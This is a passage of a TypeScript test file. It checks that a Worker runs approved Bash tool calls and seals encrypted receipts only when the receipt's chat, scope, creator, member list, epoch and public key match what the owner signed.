    expect(server.transport.assigned).toHaveBeenCalledTimes(1);
    await vi.advanceTimersByTimeAsync(29_000);
    expect(server.transport.assigned).toHaveBeenCalledTimes(1);
    await vi.advanceTimersByTimeAsync(1_000);
    expect(server.transport.assigned).toHaveBeenCalledTimes(2);
    consumer.refresh();
    await vi.advanceTimersByTimeAsync(1);
    expect(server.transport.assigned).toHaveBeenCalledTimes(3);
    await consumer.close();
  } finally {
    vi.useRealTimers();
  }
});

/**
 * Run one approved Bash call with the given receipt block, approved by an owner who signed exactly
 * the recipient it names (so only the Worker's key checks can refuse it); no result means the
 * Worker refused it.
 */
async function receiptOutcome(f: Fixture, receipt: WorkerSealedTaskRequest["receipt"], id: string) {
  const call = { ...bashCall, toolCallId: `call-${id}` };
  const recipient = receipt && {
    chatE2eeId: receipt.e2eeId,
    scope: receipt.scope,
    creatorId: receipt.creatorId,
    keyId: receipt.keyId,
  };
  const authorization = await approval(f.owner, "owner-key", call, { receipt: recipient ?? null });
  const task = await sealedTask(f, call, authorization, id, receipt);
  const { completions, bash } = await consume(f, [task.task]);
  return { completion: completions.get(id)!, bash };
}

test("a receipt is sealed only to a chat key bound to this chat, scope and audience", async () => {
  const cases: [
    string,
    (f: Fixture) => Promise<NonNullable<WorkerSealedTaskRequest["receipt"]>>,
  ][] = [
    ["another chat's key", (f) => receiptProof(f, { signed: { chatId: "other-chat" } })],
    [
      "a workspace-scope binding claimed as personal",
      (f) => receiptProof(f, { signed: { scope: "workspace" }, claim: { scope: "personal" } }),
    ],
    [
      "a personal binding claimed as workspace",
      (f) => receiptProof(f, { claim: { scope: "workspace" } }),
    ],
    [
      "an enlarged shared member list",
      (f) =>
        receiptProof(f, {
          signed: { scope: "shared", creatorId: "member", members: ["owner"] },
          claim: { members: ["owner", "mallory"] },
        }),
    ],
    ["a substituted creator", (f) => receiptProof(f, { claim: { creatorId: "member" } })],
    ["an epoch without a binding", (f) => receiptProof(f, { unbound: true })],
    [
      "a personal chat created by someone else",
      (f) =>
        receiptProof(f, {
          signed: { creatorId: "member" },
          signer: { keys: f.member, keyId: "member-key" },
        }),
    ],
    [
      "a public key other than the signed one",
      async (f) => ({
        ...(await receiptProof(f)),
        publicKey: toBase64Url((await generateEncryptionKeyPair()).publicKey),
      }),
    ],
  ];
  for (const [label, build] of cases) {
    const f = await fixture();
    const { completion, bash } = await receiptOutcome(f, await build(f), "refused");
    expect(bash.execute, label).not.toHaveBeenCalled();
    expect(completion.result, label).toBeUndefined();
    expect(completion.receipt, label).toBeUndefined();
  }
});

test("shared and workspace receipts bound to this chat are sealed and openable", async () => {
  for (const signed of [
    { scope: "shared" as const, creatorId: "member", members: ["owner", "zed"] },
    { scope: "workspace" as const, creatorId: "member" },
  ]) {
    const f = await fixture();
    const call = { ...bashCall, toolCallId: "bound" };
    const { outcomes, bash } = await run(f, [
      await sealedTask(
        f,
        call,
        await approval(f.owner, "owner-key", call, {
          receipt: {
            chatE2eeId: "chat-e2ee",
            scope: signed.scope,
            creatorId: signed.creatorId,
            keyId: "chat-key",
          },
        }),
        "bound",
        await receiptProof(f, { signed }),
      ),
    ]);
    expect(bash.execute).toHaveBeenCalledTimes(1);
    expect(outcomes[0]).toMatchObject({ ok: true });
  }
});

test("a receipt key older than an epoch already seen for the chat is refused", async () => {
  const f = await fixture();
  const newer = await receiptOutcome(f, await receiptProof(f, { epoch: 2 }), "new");
  expect(newer.completion.receipt).toBeDefined();
  const older = await receiptOutcome(f, await receiptProof(f, { epoch: 1 }), "old");
  expect(older.completion.result).toBeUndefined();
  expect(older.completion.receipt).toBeUndefined();
  expect(older.bash.execute).not.toHaveBeenCalled();
});
